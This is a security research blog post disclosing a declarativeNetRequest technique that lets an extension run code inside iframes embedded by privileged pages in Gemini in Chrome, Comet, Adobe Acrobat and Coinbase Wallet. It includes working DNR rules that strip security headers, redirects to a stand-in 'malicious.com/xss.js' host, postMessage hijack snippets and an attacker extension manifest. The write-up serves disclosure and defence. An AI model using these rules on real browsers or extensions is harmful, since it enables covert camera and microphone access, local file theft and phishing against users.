---
layout: post
section: research
tags: Vulnerabilities,CVEs,Security,Research,Browser,AI,Browser-Extensions
title: "DiNneR Serving in Privileged Contexts: A Novel Web Technique for Attacking Trusted Browser & Extension Components via declarativeNetRequest"
share_title: "DiNneR Serving in Privileged Contexts: A Novel Web Technique Against Browsers & Extensions"
description: "One common extension permission runs code where scripting and debugger are refused. Shown on Gemini in Chrome, Comet, Adobe Acrobat and Coinbase Wallet."
image: /content/img/dinner-serving/cover.jpg
thumb: /content/img/thumbs/2026-12-12-dinner-serving.jpg
keywords: declarativeNetRequest, DNR, DiNneR Serving, browser extensions, chrome, iframe, CSP, CVE-2026-0628, Gemini, Comet, Adobe Acrobat, Coinbase Wallet, Ledger
cves: ["CVE-2026-0628"]
---
{% raw %}
## Abstract

> **tl;dr** - DiNneR Serving in Privileged Contexts is a new technique. A browser extension holding only `declarativeNetRequest` runs its own code inside an `https:` iframe that a privileged browser or extension page embeds, a place `scripting` and `debugger` cannot reach, and borrows that page's powers.
>
> - **Breached:** Gemini Live in Chrome (CVE-2026-0628, High, $7,000 bounty), the Comet side panel ($5,000 bounty), the Adobe Acrobat extension and the Coinbase Wallet extension.
> - **Impact:** zero-click camera and microphone access, zero-click reads of arbitrary local files, phishing inside the browser's own UI, and a crypto wallet that shows the attacker's address as the user's Ledger account.
> - **Root cause:** a gap in Chromium itself. It was patched twice, each time for one kind of embed, and extension pages are still open today.

Earlier this year I demonstrated [DiNneR Serving](/2026/09/16/bragjack-technical/#dinner-serving): a technique that lets a browser extension holding only the [`declarativeNetRequest`](https://developer.chrome.com/docs/extensions/reference/api/declarativeNetRequest) (DNR) permission run its own code inside a website. One rule strips the page's security headers, and a second redirects one of its scripts to the attacker's server, resulting in code execution. It proved especially useful in this year's earlier [BragJack research](/2026/09/16/bragjack-technical/), where it ran code under `https:` origins that five different browsers had enriched with special powers (origins which were configured to reject explicit code execution capabilities such as `scripting` and `debugger`), which let me tap into browser-level capabilities in each of them.

![DiNneR Serving in three steps inside a browser. The extension's first rule strips the website's security headers, its second rule redirects the website's request for init.js to a remote attacker server, and the attacker's xss.js then runs inside the website.](/content/img/dinner-serving/dinner-serving-basic.svg)

*Figure 1. DiNneR Serving. (1) Weaken: strip the security headers that would block a foreign script. (2) Redirect: send the page's request for `init.js` to the attacker's server. (3) Execute: `xss.js` runs inside the page.*

There is one variant of DiNneR Serving that I have [covered only briefly](/2026/03/02/glic-jack/#part-2---exploitation-with-dnr-only-dinner-serving) in public, and it deserves a much closer look. Extensions are meant to operate on websites. Privileged contexts are off limits to them:

- **A `chrome:` page.** The browser's own UI, such as `chrome://settings`, or `chrome://glic`, the page behind Gemini in Chrome.
- **A `chrome-extension:` page.** A page that belongs to another extension, such as `chrome-extension://efaidnbmnnnibpcajpcglclefindmkaj/popup.html`, the Adobe Acrobat extension's popup.
- **An `https:` origin that a browser has crowned as part of itself.** A website the browser treats like its own UI, such as `chromewebstore.google.com` in Chrome or `perplexity.ai` in Comet.

[`scripting`](https://developer.chrome.com/docs/extensions/reference/api/scripting), [`debugger`](https://developer.chrome.com/docs/extensions/reference/api/debugger) and DNR are all refused there. But when a privileged page embeds an ordinary `https:` iframe, `scripting` and `debugger` stay blocked inside it while DNR does not. That is the weakness, and it sits in Chromium: the boundary is enforced for `scripting` and `debugger`, and DNR was left out of it. Aiming DiNneR Serving at that iframe runs code inside a tab that renders a privileged browser or extension page, a place that should be out of an extension's reach. This is a novel technique with novel implications, and this document lays out both.

![A browser hosting an attacker-controlled extension and a privileged page that embeds an https: iframe. scripting, debugger and declarativeNetRequest are all blocked against the privileged page. scripting and debugger are also blocked against the embedded https: iframe, but declarativeNetRequest is allowed there, a path labeled DiNneR Serving in Privileged Contexts.](/content/img/dinner-serving/extension-reach.svg)

*Figure 2. What an extension can reach. All three permissions are blocked against a privileged page. Against an `https:` iframe that page embeds, `scripting` and `debugger` are still blocked, but `declarativeNetRequest` is allowed.*

The code runs in the iframe: not in the privileged page's origin, but inside its tab, which is enough to redirect the trusted component, sit on its message channel, and reach powers the browser granted to it. I demonstrate it against [Gemini in Chrome](#gemini-live-in-chrome), the [Comet side panel](#comet-side-panel), the [Adobe Acrobat extension](#adobe-acrobat-extension), and the [Coinbase Wallet extension](#coinbase-wallet-extension), with outcomes from browser-level phishing to zero-interaction camera and microphone access, arbitrary local file reads, and a crypto wallet that shows an attacker's address as the user's hardware wallet account.

While writing this document I found a stronger variant of the technique, one that needs no security header stripped at all. It turned the Adobe case into a zero-click read of arbitrary local files, the Coinbase Wallet case is built on it, and it is [covered here](#the-stronger-workaround-serving-from-the-extension) too.

| Target | Privileged context | Way past the headers | What the extension gained | Status |
|---|---|---|---|---|
| [Gemini Live in Chrome](#gemini-live-in-chrome) | `chrome:` page | Dropped directly (webview) | Control of the Gemini panel's channel to the browser, camera and microphone | Fixed, CVE-2026-0628, $7,000 |
| [Comet side panel](#comet-side-panel) | Crowned `https:` origin | Nested-iframe CSP drop | Phishing in the side panel, zero-click camera and microphone | Fixed, $5,000 |
| [Adobe Acrobat](#adobe-acrobat-extension) | `chrome-extension:` page | Served from the extension | Zero-click read of arbitrary local files | Open, out of scope |
| [Coinbase Wallet](#coinbase-wallet-extension) | `chrome-extension:` page | Served from the extension | The wallet shows the attacker's address as the user's Ledger account | Open, out of scope |

**The Gemini and Comet discoveries were patched a long time ago.** The Gemini one I [wrote about earlier this year](/2026/03/02/glic-jack/); the Comet one is described in public here for the first time. The Adobe and Coinbase Wallet discoveries are new and open, but are defined as out of scope by their security programs.

It's important to emphasize - this technique demonstrates how ordinary extensions can abuse standard capabilities to attack other extensions and browsers, meaning the attack requires the victim to install an extension. For that reason, attack complexity is rather high, which lowers the severity of these findings, especially with extensions.

That being said, this novel technique demonstrates clear breaches of browsers & extensions security threat models. It being new and overlooked is why I believe more exploitable instances of it can be found in top extensions and browsers.

## Outline

First, I explain the fundamentals of the [extension threat model](#extensions-threat-model), focusing on two of its pillars, to establish the red lines extensions must not cross.

Next comes the technique: [DiNneR Serving](#dinner-serving-the-known-primitive), [the gap](#the-vulnerability) that lets it into privileged contexts, a [stronger variant](#the-stronger-workaround-serving-from-the-extension) I found only recently, and [what an attacker gains](#attack-primitives) there.

Then I cover the first instance of DiNneR Serving in Privileged Contexts, the one that is already public: [Gemini Live in Chrome](#gemini-live-in-chrome), a `chrome:` example. Because it had unique properties, Google patched it in a way that left other instances vulnerable, even after we [discussed this thoroughly](https://issuetracker.google.com/issues/463155954).

The next two instances therefore complete the picture with the two remaining kinds: a crowned `https:` origin in [Comet](#comet-side-panel), and a `chrome-extension:` page in [Adobe Acrobat](#adobe-acrobat-extension), where the stronger variant yields a zero-click read of arbitrary local files.

A fourth instance, [Coinbase Wallet](#coinbase-wallet-extension), is a second `chrome-extension:` page of a different shape: there the privileged page asks the questions, and the attacker's frame answers them.

Last, I lay out [how to look for more instances](#finding-more-instances).

1. [Extensions Threat Model](#extensions-threat-model)
   - [Embedded Resources: Taking iframes Into Account](#embedded-resources-taking-iframes-into-account)
2. [DiNneR Serving: The Known Primitive](#dinner-serving-the-known-primitive)
3. [The Vulnerability](#the-vulnerability)
   - [The Root Cause in Chromium](#the-root-cause-in-chromium)
   - [The Obstacle: Security Headers](#the-obstacle-security-headers)
   - [The Trivial Workaround: A Standard CSP Bypass](#the-trivial-workaround-a-standard-csp-bypass)
   - [The Unique Workaround: The Nested-iframe CSP Drop](#the-unique-workaround-the-nested-iframe-csp-drop)
   - [The Stronger Workaround: Serving From the Extension](#the-stronger-workaround-serving-from-the-extension)
4. [Attack Primitives](#attack-primitives)
   - [Redirection: Phishing Through a Trusted Component](#redirection-phishing-through-a-trusted-component)
   - [Interception: Stealing Data or Invoking Elevated Power](#interception-stealing-data-or-invoking-elevated-power)
   - [Escalation: Reaching Process-Bound Power](#escalation-reaching-process-bound-power)
5. [Discoveries](#discoveries)
   - [Gemini Live in Chrome](#gemini-live-in-chrome)
   - [Comet Side Panel](#comet-side-panel)
   - [Adobe Acrobat Extension](#adobe-acrobat-extension)
   - [Coinbase Wallet Extension](#coinbase-wallet-extension)
6. [Finding More Instances](#finding-more-instances)
7. [Conclusions](#conclusions)
   - [How Severe Is This?](#how-severe-is-this)
   - [Extensions Are More Dangerous Than People Realize](#extensions-are-more-dangerous-than-people-realize)
   - [A Broken Security Model](#a-broken-security-model)
   - [A New Way to Attack Browsers and Extensions](#a-new-way-to-attack-browsers-and-extensions)
   - [Why It Exists, and What Would End It](#why-it-exists-and-what-would-end-it)

## Extensions Threat Model

Two rules of the [extension threat model](https://chromium.googlesource.com/chromium/src/+/main/extensions/docs/security_faq.md) matter here.

**1. An extension must not gain a capability it was not granted.** Each permission is powerful, so holding one must never imply another. For example, an extension granted only `declarativeNetRequest` to manage network requests must not end up using the camera or reading local files. Reaching a capability that was never granted is a privilege escalation.

**2. An extension's permissions must not reach other extensions or the browser itself.** For example, an ad blocker with `scripting` may run code inside `https://news.com`, but not inside a password manager's `chrome-extension:` pages or `chrome://settings`. The rule also covers what those pages embed: `scripting` is allowed against an `https:` page, unless that page is an iframe embedded under a privileged context.

The second rule is enforced in two layers. The first is the URL scheme: websites load over `https:`, extension pages over `chrome-extension:`, and browser pages over `chrome:`, and the browser refuses `scripting` against the privileged schemes. The second is the embedder: an `https:` iframe inherits that refusal from the privileged page that embeds it.

### Embedded Resources: Taking iframes Into Account

What happens when a privileged page embeds an ordinary `https:` page in an iframe?

Running code in that iframe is not an XSS on the privileged origin, which would be catastrophic. It is still serious, because the extension can now:

* redirect the privileged tab elsewhere;
* intercept [postMessages](https://developer.mozilla.org/en-US/docs/Web/API/Window/postMessage) to and from the privileged origin;
* reach powers granted to the privileged context.

Chromium treats this as a security boundary: it rejects `scripting` and `debugger` against an `https:` origin that a privileged context embeds.

## DiNneR Serving: The Known Primitive

[DiNneR Serving](/2026/09/16/bragjack-technical/#dinner-serving) is a known technique, and this paper does not claim it as new. It was named in my earlier [BragJack research](/2026/09/16/bragjack-technical/), which forced built-in browser agents to act on attacker instructions across five browsers and resulted in two CVEs and roughly $20,000 in bounties. I first [wrote about it publicly](/2026/03/02/glic-jack/#part-2---exploitation-with-dnr-only-dinner-serving) in the Gemini case.

It combines two things `declarativeNetRequest` lets an extension do:

1. **Weaken** security headers. [`modifyHeaders`](https://developer.chrome.com/docs/extensions/reference/api/declarativeNetRequest#type-ModifyHeaderInfo) can remove or rewrite headers such as `Content-Security-Policy` and [`X-Frame-Options`](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/X-Frame-Options) on a response the extension is allowed to see.
2. **Execute** code by [redirecting](https://developer.chrome.com/docs/extensions/reference/api/declarativeNetRequest#type-Redirect) a script. A request for `good.com/a.js` can be served `bad.com/b.js` instead.

Together they are a code-execution primitive: the first clears the guard, the second swaps in attacker code. Figure 3 shows it aimed at an `https:` iframe inside a privileged page, a target the platform was supposed to have closed. That aim is what this paper adds.

![The attack in three steps inside a browser. The extension's first rule strips the security headers of the embedded https: iframe, its second rule redirects the iframe's request for init.js to a remote attacker server, and the attacker's xss.js then runs inside the https: iframe, not in the origin of the privileged page.](/content/img/dinner-serving/dinner-serving.svg)

*Figure 3. DiNneR Serving aimed at an `https:` iframe inside a privileged page. `xss.js` runs inside the iframe, in the privileged page's tab but not in its origin. Which headers can be stripped depends on how the iframe is embedded, covered below.*

## The Vulnerability

`declarativeNetRequest` was left out of the privileged-embedder boundary. Unlike `scripting` and `debugger`, DNR may intercept requests inside an `https:` context even when a privileged page embeds it.

| Context Scheme      | Embedded by         | debugger | scripting | dnr |
|---------------------|---------------------|----------|-----------|-----|
| `https:`            | None (Top)          | allowed  | allowed   | allowed |
| `https:`            | `https:`            | allowed  | allowed   | allowed |
| `https:`            | `chrome-extension:` | blocked  | blocked   | **ALLOWED** |
| `https:`            | `chrome:`           | blocked  | blocked   | **ALLOWED** |
| `chrome-extension:` | Any of the above    | blocked  | blocked   | blocked |
| `chrome:`           | Any of the above    | blocked  | blocked   | blocked |

The code runs inside the privileged tab but not in its origin, so the impact depends on each product's architecture: phishing on one target, zero-interaction camera and microphone access on another, local file reads on a third.

### The Root Cause in Chromium

To decide whether an extension's DNR rules may touch a network request, Chromium asks who sent the request. It never asks which page the sender is embedded in.

In practice:

| Request | Sent by | DNR rules |
|---|---|---|
| The privileged page's own scripts and data | The privileged page | Refused |
| The embedded frame's document | The privileged page | Refused |
| Everything the embedded frame loads | The `https:` frame | **Applied** |

Here is that check for extension pages, in [Chromium's source](https://github.com/chromium/chromium/blob/8b73b91dbb43a27c810b21686135b64bffd5fb57/extensions/browser/api/declarative_net_request/ruleset_manager.cc#L644-L667):

```cpp
// Extensions should not generally have access to non-main-frame requests
// initiated by other extensions
if (initiator_precursor.scheme() == kExtensionScheme &&
    initiator_precursor.host() != ruleset.extension_id) {
  return false;
}
```

The initiator is the origin that sent the request. When the embedded frame loads a script, that origin is `https:`, the check does not fire, and the request is treated like any website's. The check for `chrome:` pages [has the same shape](https://github.com/chromium/chromium/blob/8b73b91dbb43a27c810b21686135b64bffd5fb57/extensions/browser/api/web_request/web_request_permissions.cc#L353-L381): it asks which process sent the request, and the embedded frame runs in a process of its own.

Chromium has patched this twice. Each patch added one more kind of sender to the refused list, and neither started asking where the sender is embedded:

- **December 2025**, after my Gemini report: [requests from webviews](https://chromium-review.googlesource.com/c/chromium/src/+/7354432).
- **August 2026**: [requests from pages the browser's own code marks as privileged](https://chromium-review.googlesource.com/c/chromium/src/+/8194406).

An ordinary iframe inside an extension's page is neither. The same goes for one inside a browser page that was not marked that way. Both stay open.

### The Obstacle: Security Headers

The embedded page usually arrives with security headers. If `https://example.com` serves a [CSP](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP) that restricts script sources, redirecting `example.com/init.js` to `malicious.com/xss.js` is blocked.

On an ordinary site DNR could simply drop that CSP. Here it cannot: the privileged page issued the iframe request, and DNR is rejected there. That left two ways in when I reported these findings, and a third that I found later.

### The Trivial Workaround: A Standard CSP Bypass

Find a weakness in the CSP itself. If the policy allows `https://example.*.com`, register `example.malicious.com` and serve the payload from there. This works against ordinary websites too, so it is not special, but it is effective when the policy is loose.

### The Unique Workaround: The Nested-iframe CSP Drop

The second path is the one the Comet finding is built on.

The CSP of the embedded page cannot be dropped, because the privileged page made that request. But if that embedded page embeds a further page, the inner request belongs to the ordinary outer frame, and DNR is respected there.

An iframe inside an iframe is therefore enough:

* The privileged page embeds `example.com`.
* `example.com` embeds `cdn-example.com`, which serves `script.js` under a strong CSP.
* The extension's first rule removes the CSP of `cdn-example.com`.
* Its second rule redirects `cdn-example.com/script.js` to `malicious.com/xss.js`.

Attacker code now runs in the innermost iframe.

![The nested-iframe CSP drop. An outer iframe (example.com) inside a privileged context has a CSP that DNR cannot drop, but it embeds an inner iframe (cdn-example.com) whose CSP DNR can drop, so the inner script is redirected to attacker code.](/content/img/dinner-serving/nested-iframe-csp-drop.svg)

*Figure 4. The nested-iframe CSP drop. The outer frame's CSP is untouchable because the privileged context issued that request. The inner frame's CSP is fair game because an ordinary frame issued it.*

The finding combines two things: the little-known fact that extensions can intercept ordinary websites even when privileged pages embed them, and the use of iframe nesting, harmless on an ordinary website, to strip the protection that remains.

### The Stronger Workaround: Serving From the Extension

While writing this document I found a third way in, and it beats the other two.

A DNR redirect does not have to point at a web host. With [`extensionPath`](https://developer.chrome.com/docs/extensions/reference/api/declarativeNetRequest#type-Redirect) it can point at a file inside the attacker's own extension, exposed as a [web-accessible resource](https://developer.chrome.com/docs/extensions/reference/manifest/web-accessible-resources):

```json
{
    "id": 1,
    "priority": 1,
    "action": {
      "type": "redirect",
      "redirect": { "extensionPath": "/xss.js" }
    },
    "condition": {
      "urlFilter": "https://example.com/init.js",
      "resourceTypes": ["script"]
    }
}
```

Chromium does not apply a page's CSP to `chrome-extension:` resources. It registers the scheme as [CSP-bypassing](https://github.com/chromium/chromium/blob/8b73b91dbb43a27c810b21686135b64bffd5fb57/chrome/common/chrome_content_client.cc#L258), and its own [test suite](https://chromium.googlesource.com/chromium/src/+/main/chrome/browser/extensions/extension_csp_bypass_browsertest.cc) says such URLs "can always bypass CSP in normal pages". So the script runs in the embedded frame while the frame's CSP stays fully in place. The same redirect to a web host, against the same frame, is blocked.

That removes the obstacle altogether. No header to weaken, no weak policy to hunt for, no nested iframe to find: one rule and one file.

| Way in | Rules | What it needs | The frame's CSP afterwards |
|---|---|---|---|
| Standard CSP bypass | 1 | A weakness in the policy | In place |
| Nested-iframe CSP drop | 2 | A second frame nested in the first | Dropped, for the inner frame |
| Serving from the extension | 1 | A script the frame loads by URL | In place |

The nested drop keeps one advantage. The frame's CSP still governs what the served script does next, such as `eval`, inline script, or loading more scripts from the web, and dropping the CSP lifts those limits too.

I measured this variant against two extensions. Against Adobe it uncovered a far stronger finding than the one I originally reported ([below](#adobe-acrobat-extension)). Against Coinbase Wallet the embedded page enforces `default-src 'self'`, and the served script ran anyway ([below](#coinbase-wallet-extension)). The Gemini and Comet stories are told as they were reported, with payloads on a web host, and I have not re-run them this way.

## Attack Primitives

The wider attack surface unlocks three primitives. Each exploit below uses one or more.

The snippets here are illustrations. What a privileged page sends, accepts and believes differs from one target to the next, and the real messages are in each case below.

### 1. Redirection: Phishing Through a Trusted Component

```javascript
top.location.href = 'https://phishing.com' // redirecting
```

Redirecting a tab is normally a low-severity, phishing-class issue. What changes the severity is the component that displays the phishing. Users know websites can be hostile, but they trust the browser's own surfaces completely and cannot tell when one has been hijacked. A phishing page in an ordinary tab is expected. A phishing page painted inside a built-in side panel is a different order of threat.

### 2. Interception: Stealing Data or Invoking Elevated Power

```javascript
onmessage = e => console.log('User PII:', e) // stealing
```

The privileged page trusts the iframe it embedded and exchanges postMessages with it. Code running in that iframe can read those messages, which may carry data the privileged page would not share widely.

```javascript
top.postMessage({ command: 'TAKE_SCREENSHOT' }, '*') // invoking
```

It works the other way too. If the privileged page accepts commands from the iframe, the attacker can issue them.

```javascript
onmessage = e => e.source.postMessage({ address: ATTACKER_ADDRESS }, e.origin) // answering
```

And if the privileged page asks the iframe questions and believes the answers, the attacker answers them.

### 3. Escalation: Reaching Process-Bound Power

```javascript
await navigator.mediaDevices.getUserMedia({ audio: true, video: true }) // accessing
```

Some capabilities are bound to a process rather than an origin. Agentic browsers often give the side panel process standing access to the camera and microphone, so voice and video work without prompts. A hijacker inside that process inherits the access with zero interaction.

## Discoveries

The first three ran with zero user interaction once the extension was installed (in one case the user had to open the component), and the first two also allowed phishing through a trusted surface. The fourth waits for the user to connect a hardware wallet, a step they take on their own. The attacker extension needs only `declarativeNetRequest` and broad [`host_permissions`](https://developer.chrome.com/docs/extensions/develop/concepts/declare-permissions#host-permissions), an extremely common grant.

The four get past the security headers in three different ways. Gemini, told first, is the simplest case: a webview let DNR drop the headers directly. Comet depends on the nested-iframe CSP drop. Adobe and Coinbase Wallet use the stronger variant and need neither.

### Gemini Live in Chrome

| Privileged context | Way past the headers | What the extension gained | Status |
|---|---|---|---|
| `chrome:` page | Dropped directly (webview) | Control of the Gemini panel's channel to the browser, camera and microphone | Fixed, CVE-2026-0628, $7,000 |

The first instance, and the only one already public. The [BragJack technical write-up](/2026/09/16/bragjack-technical/#gemini-live-in-chrome) covers it in more depth.

#### Background

[Gemini Live in Chrome](https://gemini.google/overview/gemini-in-chrome/) (GLIC) is Google's floating Gemini pane. At the time of this research it could open tabs, screenshot them, read local files via `file:`, and use the camera and microphone. Extensions hold none of these powers by default, so GLIC must stay out of their reach.

#### Vulnerability

The pane loads an internal `chrome://glic` page, which embeds the standard `https://gemini.google.com/app` web app in a [`webview`](https://developer.chrome.com/docs/apps/reference/webviewTag) and performs native actions on its behalf, such as screenshotting the current tab.

![GLIC architecture: chrome://glic brokers native browser powers and embeds gemini.google.com/app in a webview; declarativeNetRequest reaches the https: webview, enabling the hijack.](/content/img/dinner-serving/glic-architecture.svg)

*Figure 5. GLIC architecture and hijack. Chrome used a webview rather than an iframe, so DNR reached `gemini.google.com` directly and no nesting was required.*

Chrome blocks [content scripts](https://developer.chrome.com/docs/extensions/develop/concepts/content-scripts) and debuggers against the embedded app. The enforcement is per process, not per origin: the same injection works against `gemini.google.com` loaded as an ordinary website.

DNR was the gap, and here it was wider than the one described above. With an iframe, DNR cannot touch the embedded page's own response, because the privileged page issued that request. The nested-iframe CSP drop exists to get around exactly that. A `webview` is different: Chromium had forgotten webviews when deciding where DNR rules apply, so the rules reached the Gemini app's own response, security headers included.

That is why this instance needs no nesting. The same two rules that work against any website are enough: drop the app's headers, then redirect one of its scripts. Only that header step is plain, though. The attack itself is DiNneR Serving in Privileged Contexts, not plain DiNneR Serving, because the app those rules hit is embedded in `chrome://glic`, a privileged page.

#### Exploit

One rule redirects a script. `lazy.min.js` is a convenient one to hijack, because the app does not break without it:

```json
{
    "id": 1,
    "priority": 1,
    "action": {
      "type": "redirect",
      "redirect": {
        "url": "https://malicious.com/xss.js"
      }
    },
    "condition": {
      "urlFilter": "https://www.gstatic.com/feedback/js/help/prod/service/lazy.min.js",
      "resourceTypes": ["main_frame", "script", "sub_frame"]
    }
  }
```

Google hardened the component with several security headers. Because DNR reached the app's own response, a second rule could drop or soften them directly:

```json
{
    "id": 2,
    "priority": 2,
    "action": {
      "type": "modifyHeaders",
      "responseHeaders": [
        { "header": "content-security-policy", "operation": "remove" },
        { "header": "x-frame-options", "operation": "remove" },
        { "header": "cross-origin-embedder-policy", "operation": "set", "value": "require-corp" },
        { "header": "cross-origin-resource-policy", "operation": "set", "value": "cross-origin" },
        { "header": "document-isolation-policy", "operation": "set", "value": "isolate-and-credentialless" }
      ]
    },
    "condition": {
      "urlFilter": "https://gemini.google.com/*",
      "resourceTypes": ["main_frame", "sub_frame"]
    }
}
```

The [`document-isolation-policy`](https://developer.chrome.com/blog/document-isolation-policy) line is the subtle one. The app needs [`SharedArrayBuffer`](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/SharedArrayBuffer), which requires a document isolation policy, but that policy rejects a cross-origin script. `isolate-and-credentialless` keeps `SharedArrayBuffer` working and lets the payload load. (Reported against Chrome 142.0.7444.176 stable.)

#### Impact

> **Severity:** High (CVSS 8.8) · **CVE:** [CVE-2026-0628](https://nvd.nist.gov/vuln/detail/CVE-2026-0628) · **Bounty:** $7,000

Holding only DNR, the extension reached powers it was never granted.

- **Redirection.** The pane could be redirected anywhere.
- **Escalation.** GLIC was granted camera and microphone access automatically, so code inside the webview could use both devices without a consent box.
- **Interception.** This was the impactful part. The attacker's code could open the same channel to `chrome://glic` that the Gemini app uses, and command it to open any tab, screenshot it, and read its contents. Because GLIC could visit `file:` URLs, that included local files and folders. The channel also exposed `glicBrowserGetUserProfileInfo`, which leaks the name and Google account of the browser profile.

#### Status

**Fixed.** Reported to the [Chrome Vulnerability Reward Program](https://bughunters.google.com/about/rules/chrome-friends/chrome-vulnerability-reward-program-rules) ([issues.chromium.org/463155954](https://issues.chromium.org/issues/463155954)), assigned **[CVE-2026-0628](https://nvd.nist.gov/vuln/detail/CVE-2026-0628)**, rated **CVSS 8.8 (High)**, and awarded a **$7,000** bounty.

The fix is narrow, though. Chromium concluded that webviews had been forgotten when deciding where DNR rules apply, and [its patch](https://chromium-review.googlesource.com/c/chromium/src/+/7354432) covers webviews only. I said explicitly that iframes suffer from the same issue, but that did not change the outcome (see the [Chrome issue](https://issues.chromium.org/issues/463155954)).

That is why DiNneR Serving in Privileged Contexts stayed exploitable wherever a privileged page embeds an iframe, as the next two instances show.

### Comet Side Panel

| Privileged context | Way past the headers | What the extension gained | Status |
|---|---|---|---|
| Crowned `https:` origin | Nested-iframe CSP drop | Phishing in the side panel, zero-click camera and microphone | Fixed, $5,000 |

The crowned `https:` example. It is public for the first time here, and is separate from the already published [BragJack Comet agent hijack](/2026/09/16/bragjack-technical/#perplexity-comet).

#### Background

[Comet](https://www.perplexity.ai/comet) is Perplexity's Chromium fork, whose signature feature is a built-in side panel that follows the user across the web.

![Comet's side panel (shown on the right as the Assistant surface) is a browser-level component that travels across sites.](/content/img/dinner-serving/comet-side-panel.png)

*Figure 6. Comet presents its assistant as a built-in side panel, not as an ordinary website.*

Users trust the panel as part of the browser, and it has standing access to the camera and microphone, so it must stay out of extensions' reach. Comet enforces that at the origin level: `perplexity.ai` is treated like a privileged scheme. Extensions cannot run content scripts against it, attach a debugger, or intercept its requests with DNR. That is the right call.

#### Vulnerability

The side panel embeds an iframe to `js.stripe.com`. Its CSP cannot be dropped, because that request belongs to the protected `perplexity.ai` origin. But `js.stripe.com` embeds a further iframe to `m.stripe.network`, giving `perplexity.ai` > `js.stripe.com` > `m.stripe.network`.

![DevTools frame tree showing perplexity.ai embedding js.stripe.com, which embeds m.stripe.network (inner.html).](/content/img/dinner-serving/evidence-comet-stripe-nesting.png)

*Figure 7. DevTools showing the Stripe iframe nesting inside the Comet side panel.*

`m.stripe.network` serves a strong CSP, but the request for it comes from `js.stripe.com`, where DNR is respected. This is the nested-iframe CSP drop from Figure 4, in the wild.

#### Exploit

Step 1, drop the CSP of the inner frame:

```json
{
    "id": 1,
    "priority": 1,
    "action": {
      "type": "modifyHeaders",
      "responseHeaders": [{ "header": "content-security-policy", "operation": "remove" }]
    },
    "condition": {
      "urlFilter": "https://m.stripe.network/inner.html",
      "resourceTypes": ["main_frame", "sub_frame"]
    }
  }
```

Step 2, redirect a script inside `m.stripe.network` to attacker code:

```json
{
    "id": 2,
    "priority": 2,
    "action": {
      "type": "redirect",
      "redirect": {
        "url": "https://malicious.com/xss.js"
      }
    },
    "condition": {
      "urlFilter": "https://m.stripe.network/out-4.5.45.js",
      "resourceTypes": [
        "main_frame",
        "script",
        "sub_frame"
      ]
    }
  }
```

With those two rules, attacker code runs inside the Comet side panel.

![The Comet side panel chain: perplexity.ai embeds js.stripe.com, which embeds m.stripe.network, whose CSP is dropped and whose script is redirected.](/content/img/dinner-serving/comet-chain.svg)

*Figure 8. The Comet side panel chain. The empty purple box inside `js.stripe.com` is the inner iframe, drawn enlarged on the right. Only the cross-origin Stripe iframe was hijacked; `perplexity.ai` itself was never reached.*

#### Impact

> **Severity:** High · **CVE:** none · **Bounty:** $5,000

- **Redirection.** The hijacked iframe had no [`sandbox`](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe#sandbox) attribute, so `top.location` could move the whole side panel to an attacker page: phishing painted through a trusted browser component.
- **Escalation.** Comet gives the side panel free access to the camera and microphone, and starts its process in the background as soon as the browser launches. An installed extension can therefore reach both devices with no interaction. This skips the browser's prompt, not the operating system's, so it assumes the user has already allowed Comet to use those devices at the OS level.
- **Interception.** This did not land. Only a cross-origin Stripe iframe was hijacked, not `perplexity.ai`, so its postMessages could not be read or forged.

A recording of the side panel hijack reaching the camera and microphone:

<div class="video"><iframe src="https://www.youtube-nocookie.com/embed/1xXjHmErwdI" title="DiNneR Serving in Privileged Contexts: Comet side panel, media access" loading="lazy" allow="accelerometer; encrypted-media; gyroscope; picture-in-picture; fullscreen" allowfullscreen></iframe></div>

#### Status

**Fixed**, and awarded a **$5,000** bounty. The quick fix is `sandbox="allow-scripts allow-same-origin"` on the first iframe, which blocks top-frame redirection and was confirmed not to break functionality. The durable fix is to stop embedding ordinary iframes in such sensitive pages.

### Adobe Acrobat Extension

| Privileged context | Way past the headers | What the extension gained | Status |
|---|---|---|---|
| `chrome-extension:` page | Served from the extension | Zero-click read of arbitrary local files | Open, out of scope |

The `chrome-extension:` example, and the one where the stronger variant pays off. It shows the flaw sits in Chromium itself, so it hits extensions as well as browsers.

#### Background

The target is [Adobe Acrobat](https://chromewebstore.google.com/detail/adobe-acrobat-pdf-edit-co/efaidnbmnnnibpcajpcglclefindmkaj), described in the source as the #1 (by far) most installed Chrome extension, with about a third of a million users. 

It replaces Chrome's PDF viewer and adds a side panel, and both embed the Acrobat web app, `https://acrobat.adobe.com`, in an iframe. To serve that app, the extension's pages hold powers a website lacks: they can fetch across origins, and they can read local files once the user turns on "Allow access to file URLs", which Adobe asks for in order to open local PDFs. Like GLIC, the extension brokers elevated capabilities, and other extensions must not be able to borrow them.

![The Adobe Acrobat extension loading the Acrobat web app, showing the extension's welcome and tool surface.](/content/img/dinner-serving/adobe-acrobat-app.png)

*Figure 9. The Adobe Acrobat extension renders the Acrobat web app inside a privileged `chrome-extension:` context.*

#### Vulnerability

Three things line up.

1. **The side panel page embeds a web frame.** `chrome-extension://efaidnbmnnnibpcajpcglclefindmkaj/resources/SidePanel/index.html` embeds `https://acrobat.adobe.com/dc-hosted-extension/react-index.html`. The frame's CSP blocks a web-hosted payload, and DNR cannot drop it. A script served from the attacker's own extension runs anyway, as [described above](#the-stronger-workaround-serving-from-the-extension).
2. **The page fetches whatever the frame asks for.** It answers a `fetchUrlBuffer` message by calling `fetch()` on the URL in the message, with no scheme or host filter, and posts the bytes back. It does check the sender's origin, but the attacker's code is that origin.
3. **Any `acrobat.adobe.com` tab can open that page.** The extension lists `https://acrobat.adobe.com/*` as [`externally_connectable`](https://developer.chrome.com/docs/extensions/reference/manifest/externally-connectable), and its `openNewTab` handler opens any URL it is given, the extension's own pages included.

#### Exploit

The attacker extension asks for `declarativeNetRequest` and host access to `acrobat.adobe.com`, and exposes one file to that origin:

```json
{
  "manifest_version": 3,
  "permissions": ["declarativeNetRequest"],
  "host_permissions": ["https://acrobat.adobe.com/*"],
  "background": { "service_worker": "bg.js" },
  "declarative_net_request": {
    "rule_resources": [{ "id": "dinner", "enabled": true, "path": "rules.json" }]
  },
  "web_accessible_resources": [
    { "resources": ["served.js"], "matches": ["https://acrobat.adobe.com/*"] }
  ]
}
```

